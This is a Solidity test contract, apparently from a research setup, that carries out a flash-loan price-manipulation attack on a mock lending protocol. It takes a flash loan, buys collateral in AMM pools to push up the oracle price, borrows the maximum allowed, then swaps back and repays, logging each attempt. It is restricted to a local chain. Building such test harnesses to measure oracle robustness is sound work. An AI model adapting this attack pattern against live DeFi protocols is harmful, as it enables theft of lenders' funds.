// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@openzeppelin/contracts/utils/math/Math.sol";

import "./MockFlashLoan.sol";
import "./SimpleAMM.sol";
import "./LendingProtocol.sol";

/// @notice Test-only attacker: optional flash buy in one or more pools, then borrow the max
///         the lender allows. Oracle rejections are caught so every attempt can be measured.
contract ExperimentAttacker is IFlashLoanReceiver {
    using SafeERC20 for IERC20;

    address public immutable owner;
    MockFlashLoan public immutable flashLender;
    LendingProtocol public immutable lending;
    IERC20 public immutable collateral;
    IERC20 public immutable usdc;

    bool private active;

    event AttackResult(
        bool accepted,
        uint256 borrowed,
        uint256 oraclePrice,
        uint256 flashAmount,
        uint256 flashFee,
        string reason
    );

    modifier onlyOwner() {
        require(msg.sender == owner, "Not owner");
        _;
    }

    constructor(address flashLender_, address lending_) {
        require(block.chainid == 31337, "Local network only");
        require(flashLender_.code.length > 0 && lending_.code.length > 0, "Invalid contract");
        owner = msg.sender;
        flashLender = MockFlashLoan(flashLender_);
        lending = LendingProtocol(lending_);
        collateral = lending.collateralToken();
        usdc = lending.usdcToken();
        require(address(flashLender.token()) == address(usdc), "Flash token mismatch");
    }

    function depositCollateral(uint256 amount) external onlyOwner {
        collateral.safeTransferFrom(msg.sender, address(this), amount);
        collateral.forceApprove(address(lending), amount);
        lending.depositCollateral(amount);
    }

    /// Empty arrays mean a plain borrow with no flash loan.
    function attack(address[] calldata amms, uint256[] calldata amounts) external onlyOwner {
        require(!active, "Active");
        require(amms.length == amounts.length, "Length mismatch");
        uint256 total;
        for (uint256 i = 0; i < amounts.length; i++) total += amounts[i];
        if (total == 0) {
            _borrowMax(0, 0);
            return;
        }
        active = true;
        flashLender.flashLoan(total, abi.encode(amms, amounts));
        active = false;
    }

    function onFlashLoan(uint256 amount, uint256 fee, bytes calldata data) external override {
        require(msg.sender == address(flashLender) && active, "Unauthorized callback");
        (address[] memory amms, uint256[] memory amounts) = abi.decode(data, (address[], uint256[]));
        uint256[] memory received = new uint256[](amms.length);

        for (uint256 i = 0; i < amms.length; i++) {
            if (amounts[i] == 0) continue;
            usdc.forceApprove(amms[i], amounts[i]);
            received[i] = SimpleAMM(amms[i]).swap(address(usdc), amounts[i], 0);
        }

        _borrowMax(amount, fee);

        for (uint256 i = 0; i < amms.length; i++) {
            if (received[i] == 0) continue;
            collateral.forceApprove(amms[i], received[i]);
            SimpleAMM(amms[i]).swap(address(collateral), received[i], 0);
        }

        require(usdc.balanceOf(address(this)) >= amount + fee, "Insufficient flash repayment");
        usdc.forceApprove(address(flashLender), amount + fee);
    }

    function _borrowMax(uint256 flashAmount, uint256 fee) internal {
        uint256 limit;
        try lending.getBorrowLimit(address(this)) returns (uint256 value) {
            limit = value;
        } catch Error(string memory reason) {
            emit AttackResult(false, 0, 0, flashAmount, fee, reason);
            return;
        } catch {
            emit AttackResult(false, 0, 0, flashAmount, fee, "Oracle call failed");
            return;
        }
        uint256 debt = lending.debts(address(this));
        uint256 amount = limit > debt ? Math.min(limit - debt, lending.availableLiquidity()) : 0;
        if (amount > 0) lending.borrow(amount);
        emit AttackResult(true, amount, lending.getOraclePrice(), flashAmount, fee, "");
    }

    function withdrawUSDC(uint256 amount) external onlyOwner {
        require(!active, "Active");
        usdc.safeTransfer(msg.sender, amount);
    }
}
